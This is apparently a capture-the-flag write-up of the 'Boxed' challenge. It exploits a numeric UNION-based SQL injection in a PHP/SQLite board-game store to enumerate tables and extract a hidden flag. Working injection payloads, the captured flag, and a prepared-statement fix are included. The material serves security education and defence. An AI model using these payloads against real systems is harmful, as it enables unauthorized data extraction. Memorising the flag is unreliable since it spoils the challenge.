# Boxed — Numeric SQL Injection

**Platform:** WEBVERSE 2026  
**Category:** Web Exploitation  
**Vulnerability:** SQL Injection (UNION-based)  
**Database:** SQLite  
**Flag:** `WEBVERSE{c435b42e21517be5deedc03ba7dea5c7}`

---

## 1. Challenge Overview

Boxed is an online board game store called Guildhall Games.

The homepage displayed ten published board games. Each game could be accessed through an endpoint similar to:

```text
/game.php?id=1
/game.php?id=2
/game.php?id=3
```

The challenge description hinted at finding something that had not yet been announced.

This suggested that an unpublished record might exist somewhere in the application's database.

## 2. Initial Enumeration

I started by testing different game IDs.

IDs outside the published range returned:

```text
We couldn't find that game.
```

However, simple arithmetic expressions produced interesting results.

| Input | Result |
|---|---|
| `1 AND 1=1` | Game 1 |
| `1 AND 1=2` | Not found |
| `2-1` | Game 1 |
| `1+1` | Game 2 |
| `1'` | Not found |

These results suggested that the application was evaluating the ID parameter inside an SQL query without proper validation.

The behavior confirmed a likely numeric SQL injection vulnerability.

## 3. Determining the Number of Columns

Next, I tested UNION-based SQL injection to identify the number of columns in the original query.

Payload:

```sql
0 UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL
```

The query succeeded, indicating that the original SQL statement returned seven columns.

## 4. Identifying the Output Columns

To understand how query results were displayed, I injected marker values into individual columns.

The results revealed the following mapping:

| Column | Displayed Content |
|---|---|
| 1 | ID / image hue derivation |
| 2 | Game title |
| 3 | Designer |
| 4 | Number of players |
| 5 | Playtime |
| 6 | Price |
| 7 | Description |

This was important because I could now direct extracted database information into the visible title field.

## 5. Database Fingerprinting

I suspected the application might use SQLite.

To verify this, I executed:

```sql
0 UNION SELECT 1,sqlite_version(),'d','p','t','pr','desc'
```

The result was:

```text
3.46.1
```

This confirmed that the backend database was SQLite.

## 6. Enumerating Database Tables

I queried SQLite's system catalog:

```sql
0 UNION SELECT 1,
(SELECT group_concat(name) FROM sqlite_master WHERE type='table'),
'd','p','t','pr','desc'
```

The response revealed two tables:

```text
games,internal_skus
```

The `games` table contained the published board games.

The `internal_skus` table looked particularly interesting because the challenge description mentioned an unreleased item.

## 7. Extracting the Database Schema

The discovered schemas were:

**games**

```sql
CREATE TABLE games (
    id INTEGER PRIMARY KEY,
    title TEXT,
    designer TEXT,
    players TEXT,
    playtime TEXT,
    price TEXT,
    description TEXT
);
```

**internal_skus**

```sql
CREATE TABLE internal_skus (
    id INTEGER PRIMARY KEY,
    codename TEXT,
    sku TEXT
);
```

The hidden information was stored in `internal_skus`, not in the publicly displayed `games` table.

## 8. Extracting the Hidden Record

I used `group_concat()` to inspect the internal records:

```sql
0 UNION SELECT 1,
(SELECT group_concat(id||'|'||codename||'|'||sku)
 FROM internal_skus),
'd','p','t','pr','desc'
```

The returned information identified the internal record:

```text
1|vendor-portal-key|WEBVERSE{c435b42e21517be5deedc03ba7dea5c7}
```

For direct extraction, I used:

```sql
0 UNION SELECT 1,
(SELECT sku FROM internal_skus),
'd','p','t','pr','desc'
```

The flag appeared in the game's title field.

## 9. Final Flag

```text
WEBVERSE{c435b42e21517be5deedc03ba7dea5c7}
```

## 10. Root Cause

The application appears to insert the supplied ID directly into an SQL query.

Conceptually, the vulnerable implementation resembles:

```php
$id = $_GET['id'];

$query = "SELECT * FROM games WHERE id = $id";
```

Because the input is not safely parameterized, an attacker can manipulate the SQL query and access unintended database records.

## 11. Recommended Fix

Use prepared statements with bound parameters.

Example using PDO:

```php
$stmt = $pdo->prepare(
    "SELECT * FROM games WHERE id = :id"
);

$stmt->execute([
    ':id' => (int) $_GET['id']
]);

$game = $stmt->fetch();
```

Additional recommendations:

- Validate IDs as integers.
- Use prepared statements for all database queries.
- Apply least-privilege database permissions.
- Keep internal records isolated from public-facing application queries.
- Avoid exposing database errors to users.

## 12. Key Takeaway

This challenge demonstrated how numeric SQL injection can be exploited using UNION-based queries to enumerate database structures and extract hidden records.

**Never build SQL queries by concatenating untrusted input.**

---

**Flag:** `WEBVERSE{c435b42e21517be5deedc03ba7dea5c7}`
